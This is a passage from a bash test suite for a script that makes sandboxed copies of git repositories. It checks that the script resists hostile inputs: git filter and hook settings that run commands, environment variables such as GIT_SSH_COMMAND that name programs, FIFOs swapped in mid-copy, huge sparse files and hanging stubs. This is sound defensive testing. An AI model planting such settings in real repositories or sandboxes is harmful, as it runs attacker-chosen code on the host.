world busy; mkdir -p "$O/ignored/busy/sub" "$O/.git/git-crypt/keys"; for f in ignored/quiet ignored/busy/f ignored/busy/sub/g .git/git-crypt/keys/k; do printf 'x\n' > "$O/$f"; done
object="$(git -C "$O" rev-parse HEAD)"; object="objects/${object:0:2}"
stub 'at_work() { : > "$1/tmp_a"; rm -f "$1/tmp_a"; }
case "${!#}" in */ignored/busy/) at_work "$O/ignored/busy" ;; */git-crypt/keys/) at_work "$O/.git/git-crypt/keys" ;; */'"$object"'/) [[ ! -e "$O/of_objects.env" ]] || at_work "$O/.git/'"$object"'" ;; */refs/tags/) at_work "$O/.git/refs/tags" ;; esac
exec "$REAL" "$@"'
CHANGED_WAS=$CHANGED FAILS_WAS=$fails; with_stub >/dev/null; CHANGED=$CHANGED_WAS fails=$FAILS_WAS      # the stub changed it
stands "busy: with somebody who never stops"
is "busy: what lies beside it is there" "xx" "$(cat "$C/ignored/quiet" "$C/ignored/busy/sub/g" | tr -d '\n')"
for f in ignored/busy git-crypt/keys; do grep -q "^WARNING:.*$f" "$TMP/err" && pass "busy: $f is said" || fail "busy: $f is said: $(said)"; done
is "busy: the history is whole" "" "$(c fsck --full --no-dangling --no-progress)"

# Where there is no copy without what never rests, there is none.
: > "$O/of_objects.env"
CHANGED_WAS=$CHANGED FAILS_WAS=$fails; with_stub >/dev/null; CHANGED=$CHANGED_WAS fails=$FAILS_WAS
refused "busy: somebody who never stops among the objects" 5 "" "somebody keeps changing"
rm -f "${O:?}/of_objects.env"
g "$O" tag one
CHANGED_WAS=$CHANGED FAILS_WAS=$fails; with_stub >/dev/null; CHANGED=$CHANGED_WAS fails=$FAILS_WAS
refused "busy: somebody who never stops among the tags" 5 "" "somebody keeps changing"

# A cp that knows no flag for copying without writing.
world old_cp; printf 'x\n' > "$O/1.env"; stub 'for a; do case "$a" in --reflink*|-c*) echo "cp: illegal option" >&2; exit 64 ;; esac; done; exec "$REAL" "$@"'
with_stub
stands "old_cp: one that refuses the flags for copying without writing"

# A git that is too old, by what it says of itself.
gits() { printf '#!/bin/sh\ncase " $* " in *" version "*) echo "git version %s" ;; *) exec "%s" "$@" ;; esac\n' "$1" "$(command -v git)" > "$TMP/stub/git"; chmod +x "$TMP/stub/git"; with_stub; rm -f "${TMP:?}/stub/git"; }
world old_git; rm -f "${TMP:?}/stub/cp"
for f in 1.8.3.1 2.30.2 '2.31.8 (Apple Git-1)'; do gits "$f"; refused "old_git: $f" 1 "" "git 2.32 or newer is needed, and this is $f"; done
printf '#!/bin/sh\ncase " $* " in *" version "*) echo "using git of the module"; echo "git version 2.30.2" ;; *) exec "%s" "$@" ;; esac\n' "$(command -v git)" > "$TMP/stub/git"; chmod +x "$TMP/stub/git"; with_stub; rm -f "${TMP:?}/stub/git"
refused "old_git: one that says something before" 1 "" "git 2.32 or newer is needed, and this is 2.30.2"
O="$TMP/orig/not_git"; for f in 2.32.0 '2.39.5 (Apple Git-154)' 2.100.GIT 3.0.1 next; do gits "$f"; refused "old_git: not $f" 3 not-git ""; done

# What the caller's surroundings lead into the original. A temporary folder there would put
# the settings that are written here into the agent's hands.
world tmp_inside; mkdir "$O/tmp.env"; ln -s "$O/tmp.env" "$TMP/tmp_link"; printf '#!/bin/sh\necho "$*" >> "%s"\nexec "%s" "$@"\n' "$TMP/asked" "$(command -v mktemp)" > "$TMP/stub/mktemp"; chmod +x "$TMP/stub/mktemp"; rm -f "${TMP:?}/stub/cp"
for f in "$O/tmp.env" tmp.env "$TMP/tmp_link" "$TMP/no/such"; do
  rm -f "${TMP:?}/asked"; C="$TMP/copies/tmp_inside.$(( ++RUNS ))"; ( cd "$O" && PATH="$TMP/stub:$PATH" TMPDIR="$f" "$SCRIPT" "$O" "$C" ) >"$TMP/out" 2>"$TMP/err"; RC=$? OUT=""
  is "tmp_inside: TMPDIR=${f/"$TMP"/…} does not count" "0 -d /tmp/copy-make.XXXXXX" "$RC $(cat "$TMP/asked")"
done
mkdir "$TMP/half2"; rm -f "${TMP:?}/asked"; C="$TMP/copies/tmp_inside.$(( ++RUNS ))"; PATH="$TMP/stub:$PATH" TMPDIR="$TMP/half2" "$SCRIPT" "$O" "$C" 2>"$TMP/err"
is "tmp_inside: one that lies elsewhere does" "-d $TMP/half2/copy-make.XXXXXX" "$(cat "$TMP/asked")"; rm -f "${TMP:?}/stub/mktemp"
# One whose own path has a name in it that git's directories have too.
mkdir -p "$TMP/info/lfs/objects"; C="$TMP/copies/tmp_inside.$(( ++RUNS ))"; TMPDIR="$TMP/info/lfs/objects" "$SCRIPT" "$O" "$C" 2>"$TMP/err"; RC=$?
is "tmp_inside: one below a folder named info" "0 $NOWHERE/a-folder" "$RC $(c remote get-url origin)"
# A path to the user's settings that is not whole goes from the original for git.
world config_relative; commit_in "$O" .gitattributes '*.up filter=up'; commit_in "$O" b.up small; g "$O" push -q origin main; cp "$TMP/gitconfig" "$O/mine.env"; spied "$O/mine.env" relative; rm -f "${TMP:?}/ran"
for f in GLOBAL SYSTEM; do
  ( export "GIT_CONFIG_$f=mine.env"; make; printf '%s\n%s\n' "$RC" "$C" > "$TMP/relative" ); { read -r RC; read -r C; } < "$TMP/relative"; RUNS=$(( RUNS + 1 ))
  unspied "config_relative: GIT_CONFIG_$f=mine.env, a file of the original's"
  is "config_relative: there is a copy, as git stores the file" "0 small" "$RC $(cat "$C/b.up")"
done
# A program in the PATH can look in the folder it is started in, and above, for what to run, as
# those of version managers do. Stand-ins for all that is used, which tell where they were
# started with such a file about: in no folder of the original's or the copy's, but for cp and
# head, which have to be where they copy from, and the one find with which carry() counts the
# names in a folder. That one runs where a folder has the size 0, as each empty one has on btrfs.
world shims; mkdir -p "$TMP/shims" "$TMP/crypts" "$O/.git/git-crypt/keys" "$O/node_modules/a"; g "$O" submodule add -q "$TMP/remote/lib0.git" lib; for f in . lib node_modules/a; do ln -s "$TMP/crypts/versions" "$O/$f/.tool-versions"; done
printf '#!/bin/sh\n[ "$1" = smudge ] || exit 1\nsed "s/small/$(cat "$(git rev-parse --git-dir)/git-crypt/keys/default")/"\n' > "$TMP/crypts/git-crypt"; chmod +x "$TMP/crypts/git-crypt"; printf open > "$O/.git/git-crypt/keys/default"
printf '*.up filter=git-crypt\n*.one filter=mine\n*.bin filter=lfs\n' > "$O/.gitattributes"; for f in b.up b.one b.bin its.env node_modules/a/1; do printf 'small\n' > "$O/$f"; done; g "$O" add .; g "$O" commit -qm all; g "$O" push -q origin main
globally filter.mine.smudge 'cat; git config my.value'; globally my.value mine; g "$O" config filter.git-crypt.smudge '"git-crypt" smudge'; g "$O" config filter.git-crypt.required true
if command -v git-lfs >/dev/null 2>&1; then g "$O" config filter.lfs.smudge 'git-lfs smudge -- %f'; g "$O" config filter.lfs.process 'git-lfs filter-process'; g "$O" config filter.lfs.required true; fi
tools=(git git-lfs git-crypt stat ls find sleep sort awk sed tr grep cat mkdir mv rm rmdir chmod readlink touch mktemp ps mkfifo dirname basename id uname)
for f in "${tools[@]}"; do r="$(PATH="$TMP/crypts:$PATH" type -P "$f")" || continue
  printf '#!/bin/sh\nd="$(pwd -P)"; [ "$*" != ". -mindepth 1 -maxdepth 1 -print0" ] || d=""; while [ -n "$d" ]; do if [ -L "$d/.tool-versions" ] || [ -e "$d/.tool-versions" ]; then echo "%s in $(pwd -P)" >> "%s"; break; fi; d="${d%%/*}"; done\necho "%s" >> "%s"\nexec "%s" "$@"\n' "$f" "$TMP/ran" "$f" "$TMP/shimmed" "$r" > "$TMP/shims/$f"; chmod +x "$TMP/shims/$f"; done
rm -f "${TMP:?}/ran" "${TMP:?}/shimmed"; WAS="$PATH"; PATH="$TMP/shims:$PATH"
C="$TMP/copies/shims.$(( ++RUNS ))/shims" S="$TMP/copies/shims.$RUNS/side"; mkdir -p "${C%/*}"; ( cd "$O" && "$SCRIPT" --for-container="../../copies/shims.$RUNS/side" . "../../copies/shims.$RUNS/shims" ) >"$TMP/out" 2>"$TMP/err"; RC=$? OUT=""; PATH="$WAS"; apart
unspied "shims: no program is started where the branch or a container says which one that is"
stands "shims: started in the original, with paths that are not whole" 'HEAD|.|main' 'HEAD|lib|-'
is "shims: the filters worked, and the files are there" "open small mine small small small" "$(cat "$C/b.up" "$C/b.one" "$C/its.env" "$C/node_modules/a/1" "$C/b.bin" | tr '\n' ' ' | sed 's/ $//')"
is "shims: the premise, they were used" "" "$(for f in git git-crypt stat ls mkdir rm $(type -P git-lfs >/dev/null && echo git-lfs); do grep -qx "$f" "$TMP/shimmed" || printf '%s ' "$f"; done)"

# git's own variables: none of them has a say, but where the user's settings are.
world variables; printf 'x\n' > "$O/1.env"; commit_in "$O" .gitattributes '*.up filter=up'; commit_in "$O" b.up small; g "$O" push -q origin main; rm -f "${TMP:?}/ran"
( export GIT_TRACE=1 GIT_TRACE_SETUP=1 GIT_TRACE2=1 GIT_CURL_VERBOSE=1 GIT_EXTERNAL_DIFF="$TMP/bin/spy" GIT_PAGER="$TMP/bin/spy" GIT_SSH_COMMAND="$TMP/bin/spy" GIT_EXEC_PATH="$TMP/no/such" GIT_ATTR_SOURCE=nothing GIT_CEILING_DIRECTORIES="$TMP/orig" GIT_REF_PARANOIA=1 GIT_ATTR_NOSYSTEM=1 GIT_FLUSH=1 GIT_ICASE_PATHSPECS=1 GIT_REPLACE_REF_BASE=refs/heads/ GIT_ALLOW_PROTOCOL=ext \
    GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=filter.up.smudge GIT_CONFIG_VALUE_0='tr a-z A-Z'; make; printf '%s\n%s\n' "$RC" "$C" > "$TMP/variables" ); { read -r RC; read -r C; } < "$TMP/variables"; OUT="" RUNS=$(( RUNS + 1 ))
stands "variables: with everything set that talks, or names a program"
unspied "variables: none of the programs runs"
is "variables: nothing is said, and the settings that they give count" " SMALL" "$(said) $(cat "$C/b.up")"

# ── Files without an end, and ones that wait ─────────────────────────────────

# A file of 500 GB takes no room at all, and to read it hours. Without make(), which would read
# the original itself.
huge() { perl -e 'open my $f, ">", $ARGV[0] or die; truncate $f, 500 * 2**30 or die' "$1" 2>/dev/null; }
huge_one() { C="$TMP/copies/huge.$(( ++RUNS ))" S=""; OUT="$(p_timeout 60 "$SCRIPT" "$O" "$C" 2>"$TMP/err")"; RC=$?; apart; }
if huge "$TMP/huge"; then
  rm -f "$TMP/huge"
  world huge; mkdir -p "$O/ignored/x"; huge "$O/ignored/x/.git"; printf 'x\n' > "$O/ignored/f"
  huge_one
  is "huge: a .git file in an ignored folder" "0 x NOTE " "$RC $(cat "$C/ignored/f") $(grep -v ' keeps them for a container: the setting remote\.origin\.url$' "$TMP/err" | cut -c1-4 | tr '\n' ' ')"
  for f in config commondir packed-refs shallow index config.worktree info/exclude info/sparse-checkout refs/tags/x hooks/pre-commit objects/info/alternates; do
    world "huge_$(( RUNS + 1 ))"; rm -f "${O:?}/.git/${f:?}"; huge "$O/.git/$f"
    huge_one
    refused "huge: .git/$f" 5 "" "${f##*/} is larger than"
  done
  world huge_git; mv "$O/.git" "$O/.git.d"; huge "$O/.git"
  huge_one
  refused "huge: .git itself" 5 "" ".git is larger than"
else skip "huge: no such file can be made here"; fi
# git reads the lists of patterns where they stand, and looks into each repository on its way.
for f in .gitignore .git/HEAD .git/commondir; do
  world "pipe_listed_$(( RUNS ))"; mkdir "$O/new"; [[ "$f" == .gitignore ]] || { mkdir -p "$O/new/.git"/{objects,refs}; printf 'ref: refs/heads/main\n' > "$O/new/.git/HEAD"; }; rm -f "${O:?}/new/${f:?}"; mkfifo "$O/new/$f"
  make
  refused "pipe_listed: new/$f is a pipe" 5 "" "/new/$f"
done
# A pipe that takes the place of a file while cp looks at it.
world pipe_meanwhile; mkdir "$O/ignored"; printf 'mine\n' > "$O/ignored/f"
stub 'if [[ "$*" == *"./f "*ignored* && ! -e "$TMP/piped" ]]; then
  : > "$TMP/piped"; mv "$O/ignored/f" "$O/f.was"; mkfifo "$O/ignored/f"
  (sleep 1; mv -f "$O/f.was" "$O/ignored/f") >/dev/null 2>&1 9>&- &
  exec cat "$O/ignored/f"
fi; exec "$REAL" "$@"'
CHANGED_WAS=$CHANGED FAILS_WAS=$fails; with_stub >/dev/null; CHANGED=$CHANGED_WAS fails=$FAILS_WAS      # the stub changed it
[[ -e "$TMP/piped" ]] || fail "pipe_meanwhile: the premise, it was one"
is "pipe_meanwhile: cp does not wait for good, and the next try has the file" "0 mine " "$RC $(cat "$C/ignored/f" 2>&1) $(said)"

# Those of the user's own files that git reads for each command can lie in the original, as in a
# repository of dotfiles, or be links into it. A container can make a pipe of one.
world their_lists; mkdir "$O/ignored" "$TMP/xdg" "$TMP/xdg/git"; printf '*.glob\n' > "$O/ignored/ignore"; printf 'x\n' > "$O/1.glob"; ln -s "$O/ignored/ignore" "$TMP/xdg/git/ignore"
globally core.excludesFile "$O/ignored/ignore"
make
stands "their_lists: the user's own core.excludesFile lies in the original"
is "their_lists: and counts" "x " "$(cat "$C/1.glob") $(said)"
cp "$TMP/gitconfig.clean" "$TMP/gitconfig"; for f in core.excludesFile core.attributesFile; do git config --file "$TMP/gitconfig" --unset "$f"; done; XDG_CONFIG_HOME="$TMP/xdg" make
is "their_lists: one at its usual place, a link into the original, counts" "0 x " "$RC $(cat "$C/1.glob") $(said)"
rm -f "${O:?}/ignored/ignore"; mkfifo "$O/ignored/ignore"; mkfifo "$O/ignored/attributes"; ln -s "$O/ignored/attributes" "$TMP/xdg/git/attributes"
XDG_CONFIG_HOME="$TMP/xdg" make
is "their_lists: pipes in their place: there is a copy, and both are said" "0 2" "$RC $(grep -c '^WARNING: your own core\.\(excludesFile\|attributesFile\) does not count, since it leads to a link in the original, or to no file: ' "$TMP/err")"
XDG_CONFIG_HOME="$TMP/xdg" make --no-ignored
is "their_lists: also without the ignored files" 0 "$RC"
rm -f "${O:?}/ignored/ignore"; ln -s "$OUTSIDE/ignore" "$O/ignored/ignore"
XDG_CONFIG_HOME="$TMP/xdg" make
is "their_lists: a link in the original is not followed" "0 1" "$RC $(grep -c '^WARNING: your own core.excludesFile does not count' "$TMP/err")"
mkdir "$TMP/orig/dotfiles"; mkfifo "$TMP/orig/dotfiles/ignore"; globally core.excludesFile "$TMP/orig/dotfiles/ignore"
make
is "their_lists: a pipe in another repository" "0 1" "$RC $(grep -c '^WARNING: your own core.excludesFile does not count, since it cannot be read, or not within 20 seconds' "$TMP/err")"
mkfifo "$O/ignored/conf"; globally include.path "$O/ignored/conf"
make
cp "$TMP/gitconfig.clean" "$TMP/gitconfig"
refused "their_lists: a pipe that the user's own settings include" 5 "" "git has not read your own settings within 20 seconds"

# Nobody knows all that git opens by itself. So each has a time limit, but where it starts a
# filter, which takes as long as it does.
waits() {  # <pattern of arguments>: with a git that waits for good there
  mkdir -p "$TMP/waitgit"; printf '#!/bin/sh\ncase " $* " in %s) exec sleep 71234 ;; esac\nexec "%s" "$@"\n' "$1" "$(command -v git)" > "$TMP/waitgit/git"; chmod +x "$TMP/waitgit/git"
  PATH="$TMP/waitgit:$PATH" make
}
changed_script -e 's/^LASTS=300$/LASTS=2/' -e 's/LASTS=3600 /LASTS=2 /' -e 's/LASTS=1800 /LASTS=2 /' -e 's/^  timed 60 by_itself/  timed 2 by_itself/' -e 's/ stuck 60 / stuck 2 /'
world every_git_waits; g "$O" gc -q; commit_in "$O" b.up small; commit_in "$O" .gitattributes '*.up filter=up'; g "$O" push -q origin main
for f in '*" version "*' '*" --get core.bare "*' '*" for-each-ref "*' '*" symbolic-ref "*' '*" cat-file "*' '*" rev-list "*' '*" pack-objects "*' '*" index-pack "*' '*" show-index "*' '*" read-tree "*' '*" ls-files -s "*' '*" check-ignore "*'; do
  [[ "$f" != *check-ignore* ]] || printf 'x\n' > "$O/1.env"
  waits "$f"
  refused "waits: a git that never ends: $f" 5 "" " seconds, so there is no copy."
  is "waits: said once, and none is left" "1 0" "$(wc -l < "$TMP/err" | tr -d ' ') $(ps -Ao args | grep -c '^sleep 71234')"
done
globally filter.up.smudge 'sleep 4; tr a-z A-Z'
make
is "waits: but for a filter it does" "0 SMALL" "$RC $(cat "$C/b.up")"
script_again

# A container can write a path that leads to a disk which does not answer. There is none here, so
# cd is one that waits for good at such a path.
changed_script -e 's/^whereabouts() { cd /whereabouts() { [[ "$1" != *DEAD* ]] || exec sleep 71235; cd /' -e 's/^    until cd -P -- "${way:-\/}"/    until { [[ "$way" != *DEAD* ]] || exec sleep 71235; cd -P -- "${way:-\/}"; }/' -e 's/timed 60 lead_back/timed 2 lead_back/' -e 's/timed 20 whereabouts/timed 2 whereabouts/' \
  -e 's/^same_folder() { /same_folder() { [[ "$1" != *DEAD* ]] || exec sleep 71236; /' -e 's/timed 20 same_folder/timed 2 same_folder/'
world dead_disk; mkdir "$O/ignored"; ln -s /DEAD/x "$O/ignored/b"; ln -s "$O/a.txt" "$O/ignored/a"; ln -s /usr/bin/env "$O/ignored/c"; ln -s b "$O/ignored/d"; mkdir "$O/ignored/w"; printf 'gitdir: /DEAD/worktrees/w\n' > "$O/ignored/w/.git"
g "$O" config core.excludesFile /DEAD/ignore
make
stands "dead_disk: ignored links and a setting that name one"
is "dead_disk: what cannot be told stays out, and is said" "d NOTE: ignored links into the original are not in the copy, nor to a folder above it: ignored/a NOTE: not in the copy, since they are repositories of their own: ignored/w WARNING: core.excludesFile does not count, since the disk that it names does not answer, and a container can have set it: /DEAD/ignore WARNING: ignored links are not in the copy, since the disk that the first names did not answer within a minute, and any can lead into the original: ignored/b and 1 more " "$(ls "$C/ignored") $(LC_ALL=C sort "$TMP/err" | tr '\n' ' ')"
rm -rf "${O:?}/.git"; printf 'gitdir: /DEAD/git\n' > "$O/.git"
make
refused "dead_disk: a .git that names one" 3 not-git ""
rm -f "${O:?}/.git"; ln -s /DEAD/git "$O/.git"
make
refused "dead_disk: or leads there" 3 not-git ""
script_again
is "dead_disk: nothing is left waiting" 0 "$(ps -Ao args | grep -c '^sleep 7123')"

# Thousands of names that are to be looked at one by one are looked at in one go.
world many_strays; mkdir "$O/some"; printf '/some/*\n!/some/keep\n' >> "$O/.gitignore"; commit_in "$O" some/keep; ( cd "$O/some" && awk 'BEGIN { for (i = 0; i < 3000; i++) print "GIT~" i }' | xargs touch ); for (( i = 0; i < 300; i++ )); do mkdir -p "$O/r/$i"/{objects,refs}; : > "$O/r/$i/HEAD"; : > "$O/r/$i/objects/k"; : > "$O/r/$i/refs/k"; done; g "$O" add r .gitignore; g "$O" commit -qm r; g "$O" push -q origin main
i=$SECONDS; LIMIT=120 make
is "many_strays: the names are gone, and the folders are the branch's" "0 keep 1 1" "$RC $(ls "$C/some") $(grep -c ' has folders that git takes for repositories (300), ' "$TMP/err") $(grep -c "^WARNING: not in the copy, since git on the host would have taken it, .* and 2999 more$" "$TMP/err")"

# Lists that would take all of a machine's memory are not read: of the ignored files, where each
# is one by itself; of refs; and of what the branch has.
world long_lists; mkdir "$O/many"; ( cd "$O/many" && awk 'BEGIN { for (i = 0; i <= 100000; i++) print i ".env" }' | xargs touch )
LIMIT=300 make
refused "long_lists: more ignored files than anybody has" 5 "" "Without them there is a copy (SANDBOX_COPIES_IGNORED=off in sandbox.local.env)"
[[ "$(said)" == *"Most, 100001, are in $(p_realdir "$O")/many. If they are yours, a line in .gitignore on the default branch"* ]] && pass "long_lists: which says where they are, and what ends it" || fail "long_lists: which says where they are, and what ends it: $(said)"
printf '/many/\n' > "$O/.gitignore"; g "$O" commit -qam many; g "$O" push -q origin main
LIMIT=300 make
is "long_lists: and it does" "0 100001" "$RC $(find "$C/many" -type f | wc -l | tr -d ' ')"
LIMIT=300 make --no-ignored
stands "long_lists: without them there is one, too"
changed_script -e 's/^MOST=33554432 /MOST=2000 /'
world long_names; for (( i = 0; i < 20; i++ )); do printf 'x\n' > "$O/$(printf '%0150d' "$i").env"; done
make
refused "long_lists: longer names than anybody has" 5 "" "Without them there is a copy (SANDBOX_COPIES_IGNORED=off in sandbox.local.env)"
world long_refs; for (( i = 0; i < 20; i++ )); do printf '%s refs/tags/%0150d\n' "$(git -C "$O" rev-parse HEAD)" "$i"; done >> "$O/.git/packed-refs"
make
refused "long_lists: more refs" 5 "" "the branches and tags are a list of more than"
script_again
world long_modules; awk 'BEGIN { for (i = 0; i < 40000; i++) printf "[submodule \"m%d\"]\n\tpath = m%d\n", i, i }' > "$O/.gitmodules"; g "$O" add .gitmodules; g "$O" commit -qm modules; g "$O" push -q origin main
make
refused "long_lists: more submodules" 5 "" ".gitmodules is larger than 1 MB"

# Some objects that are more files than a disk holds: a tree that has one tree ten times, and so on.
world tree_of_trees; line() { local i; for i in 0 1 2 3 4 5 6 7 8 9; do printf '%s %s %s\tf%s\n' "$1" "$2" "$3" "$i"; done; }
i="$(line 100644 blob "$(git -C "$O" rev-parse HEAD:a.txt)" | git -C "$O" mktree)"; for f in 1 2 3 4 5 6 7 8; do i="$(line 040000 tree "$i" | git -C "$O" mktree)"; done; g "$O" update-ref refs/remotes/origin/main "$(git -C "$O" commit-tree -m x -p HEAD "$i")"
make
refused "tree_of_trees: a branch of a billion files" 5 "" "the branch has more than 5000000 files"
# None of git's takes more memory for one thing than is sane, wherever it is started.
world memory; g "$O" gc -q; g "$O" submodule add -q "$TMP/remote/leaf0.git" lib; g "$O" commit -qm lib; g "$O" push -q origin main; printf 'x\n' > "$O/1.env"
mkdir -p "$TMP/memory"; printf '#!/bin/sh\nprintf "%%s\\n" "${GIT_ALLOC_LIMIT:-none}" >> "%s"\nexec "%s" "$@"\n' "$TMP/limits.git" "$(command -v git)" > "$TMP/memory/git"; chmod +x "$TMP/memory/git"; rm -f "${TMP:?}/limits.git"
LIMIT=300 PATH="$TMP/memory:$PATH" make
is "memory: each git has a limit" "0 1g 256m" "$RC $(sort -u "$TMP/limits.git" | tr '\n' ' ' | sed 's/ $//')"
# What takes long says so, once for each while, and how to have less of it.
world still; mkdir -p "$O"/ignored/{1,2,3}/4; printf 'x\n' > "$O/ignored/1/4/f"
changed_script -e 's/^SAY_AT=30$/SAY_AT=0/'; make; script_again
is "still: it says that it goes on, and where" "0 1" "$RC $(grep -c '^NOTE: still copying, after 0:0[0-9] minutes: the settings and branches are read$' "$TMP/waited")"
# What is told of the folders is a list as well: its length has nothing to do with how large a ref
# may be; and where one of those who copy is ended there is no copy.
world told; for (( i = 0; i < 60; i++ )); do mkdir -p "$O/.git/refs/remotes/origin/team$i/$(printf '%040d' "$i")"; git -C "$O" rev-parse HEAD > "$O/.git/refs/remotes/origin/team$i/$(printf '%040d' "$i")/topic"; done; mkdir -p "$O/ignored/die"; printf 'x\n' > "$O/ignored/die/f"
changed_script -e 's/SKIP=locked LIMIT=4096 /SKIP=locked LIMIT=1 /'; LIMIT=300 make; script_again
is "told: of many folders in refs/ all are there" "0 61" "$RC $(c for-each-ref --format='%(refname)' refs/remotes/origin | grep -vc 'origin/HEAD$')"
changed_script -e 's/^    still_at "$at"$/    [[ "$at" != *\/die ]] || kill -KILL "$BASHPID"/'; make; script_again
refused "told: one of those who copy is ended" 5 "" "the ignored files cannot be copied: a cp was ended"
# A copy's disk that takes no access lists: GNU's cp says so of a file that is there by then.
if [[ "$OSTYPE" != darwin* ]]; then
  world no_lists; mkdir "$O/ignored"; for f in a b; do printf 'x\n' > "$O/ignored/$f"; done
  stub '"$REAL" "$@" || exit; case "$*" in *ignored*) echo "cp: preserving permissions for '"'./copy/ignored/a'"': Operation not supported" >&2; exit 1 ;; esac'; with_stub
  is "no_lists: the files are there, and that is said" "0 a b 1" "$RC $(ls "$C/ignored" | tr '\n' ' ')$(grep -c "^WARNING: the copy's disk takes no access lists, .*/ignored$" "$TMP/err")"
else skip "no_lists: a Mac's cp says it in other words"; fi
# Another disk that is mounted in an ignored folder. (By a table of mine: nobody may mount here.)
world mounted_in; mkdir -p "$O/ignored/disk one/x" "$O/ignored/two" "$O/sub"; for f in "ignored/disk one/x/f" ignored/two/f; do printf 'x\n' > "$O/$f"; done; printf '%s\n' "1 2 0:3 / / rw - ext4 x rw" "3 2 0:4 / $(p_realdir "$O" | sed 's/ /\\040/g')/ignored/disk\\040one rw - nfs x:/y rw" > "$TMP/table"
changed_script -e "s,/proc/self/mountinfo,$TMP/table,g"; make; script_again
is "mounted_in: it is not copied, and that is said" "0 two 1" "$RC $(ls "$C/ignored") $(grep -c '^WARNING: not in the copy, since it is another disk that is mounted there: .*/ignored/disk one"$' "$TMP/err")"
# A name with a letter in it by which this script would take it for another one.
world their_bytes; mkdir "$O/ignored"; for f in $'co\xc3\xa4' $'de\x61\xcc\x88' 日本 $'の\xe3\x81\x8b\xe3\x82\x99'; do printf 'x\n' > "$O/ignored/$f"; mkdir "$O/ignored/in $f"; printf 'x\n' > "$O/ignored/in $f/$f"; done
make
is "their_bytes: the names are the same bytes, composed or not" "$(cd "$O/ignored" && find . | LC_ALL=C sort | od -An -tx1)" "$(cd "$C/ignored" && find . | LC_ALL=C sort | od -An -tx1)"
world odd_letter; mkdir "$O/ignored"; printf 'x\n' > "$O/ignored/a"$'\001'"b"
make
refused "odd_letter: a control character that nobody writes" 5 "" "ignored/a?b"

# Whatever program fails in the middle of its work, a full disk or a machine without memory, at
# whichever of its calls: there is no copy then, or it is the same as ever, and so is what is said
# of it. One world with something for each list; and of each program one call of each kind, for
# there are hundreds (FAULTS=all: every one).
world faults; for f in lib lib2; do g "$O" submodule add -q "$TMP/remote/leaf0.git" "$f"; done; printf '/part/*\n!/part/keep\n' >> "$O/.gitignore"; commit_in "$O" part/keep; commit_in "$O" .gitattributes $'*.up filter=up\n*.no filter=nobody'; commit_in "$O" b.up small; commit_in "$O" b.no; commit_in "$O" out/x; gitlike "$O/bare" HEAD objects refs; : > "$O/bare/objects/k"; : > "$O/bare/refs/k"; g "$O" add -f bare; g "$O" commit -qm more; g "$O" tag v1; g "$O" push -q origin main v1 main:other; g "$O" fetch -q; g "$O" repack -q -d; commit_in "$O" late.txt; g "$O" push -q origin main
mkdir -p "$O"/ignored/{one/two,run,own/.git,.hg} "$O"/uv/lib "$O"/hidden; printf '*\n' | tee "$O/uv/.gitignore" > "$O/hidden/.gitignore"; for f in ignored/{a,b,one/c,one/two/d,GIT~1} part/{e,f} uv/lib/g 1.env lib/2.env lib2/3.env hidden/h; do printf 'x\n' > "$O/$f"; done
printf 'ref: refs/heads/main\n' > "$O/ignored/own/.git/HEAD"; mkfifo "$O/ignored/run/pipe"; ln -s a "$O/ignored/m"; ln -s "$O/a.txt" "$O/ignored/into"; ln -s ../../part/e "$O/ignored/one/n"; printf 'x\n' > "$O/.git/hooks/pre-push"; mkdir -p "$O/.git/hooks/deep/x"; printf 'x\n' > "$O/.git/hooks/deep/x/y"
i="$(lfs_name 'mine\n')"; mkdir -p "$O/.git/lfs/objects/${i%/*}"; printf 'mine\n' > "$O/.git/lfs/objects/$i"; mkdir -p "$O/.git/lfs/objects/00/00"; printf 'x\n' > "$O/.git/lfs/objects/00/00/$(printf '%064d' 0)"; g "$O" config filter.nobody.smudge 'echo LEAK'; g "$O" config core.hooksPath x
# And what has a word for "none", or something else to fall back to: another default branch than
# main, which is there too, a filter and a list of ignored files of the user's own, and a sparse
# checkout whose settings stand in config.worktree.
g "$O" push -q origin main:develop; g "$O" fetch -q; g "$O" remote set-head origin develop; globally filter.up.smudge 'tr a-z A-Z'; printf 'notes.mine\n' > "$TMP/ignore.mine"; globally core.excludesFile "$TMP/ignore.mine"; printf 'x\n' > "$O/notes.mine"
g "$O" config extensions.worktreeConfig true; git config --file "$O/.git/config.worktree" core.sparseCheckout true; mkdir -p "$O/.git/info"; printf '/*\n!/out/\n' > "$O/.git/info/sparse-checkout"
faulty="$TMP/faulty"; mkdir "$faulty" "$TMP/fault"; tools=(cat awk sort tr sed find readlink grep uniq git cp stat ls chmod mkdir df head wc)
for f in "${tools[@]}"; do cat > "$faulty/$f" <<STUB; chmod +x "$faulty/$f"; done
#!/bin/sh
# the real one, but for its call number \$FAULT_AT: that ends after half of what it has to say.
# Every program is called by its whole path here: by its name it would be a stand-in, this one too.
[ "\${FAULT_OF:-}" = $f ] || exec "$(command -v "$f")" "\$@"
n=1; until $(command -v mkdir) "\$FAULT_IN/\$n" 2>/dev/null; do n=\$((n + 1)); done
printf '%s\n' "\$*" > "\$FAULT_IN/\$n/called"
[ "\$n" = "\$FAULT_AT" ] || exec "$(command -v "$f")" "\$@"
printf '%s\n' "\$*" > "\$FAULT_IN/what"; "$(command -v "$f")" "\$@" > "\$FAULT_IN/out"; s="\$($(command -v wc) -c < "\$FAULT_IN/out")"; [ "\$s" -lt 2 ] || $(command -v head) -c "\$((s / 2))" "\$FAULT_IN/out"
echo "$f: write error: No space left on device" >&2
[ "\$FAULT_HOW" = 2 ] || kill -KILL \$\$
exit 2
STUB
fault() {  # <program> <number of its call> [<2, or KILL>]: a copy to a folder of its own, and what it is like
  local d="$TMP/fault/$1.$2"; mkdir -p "$d/in" "$d/out" "$d/tmp"
  PATH="$faulty:$PATH" TMPDIR="$d/tmp" FAULT_OF="$1" FAULT_AT="$2" FAULT_HOW="${3:-2}" FAULT_IN="$d/in" p_timeout 1500 "$SCRIPT" --for-container="$d/out/side" "$O" "$d/out/copy" >/dev/null 2>"$d/err"; echo "$?" > "$d/rc"
  [[ "$(cat "$d/rc")" == 0 || ( ! -e "$d/out/copy" && ! -e "$d/out/side" ) ]] || echo "half a copy is left" > "$d/rc"
  [[ "$(cat "$d/rc")" != 0 ]] || {
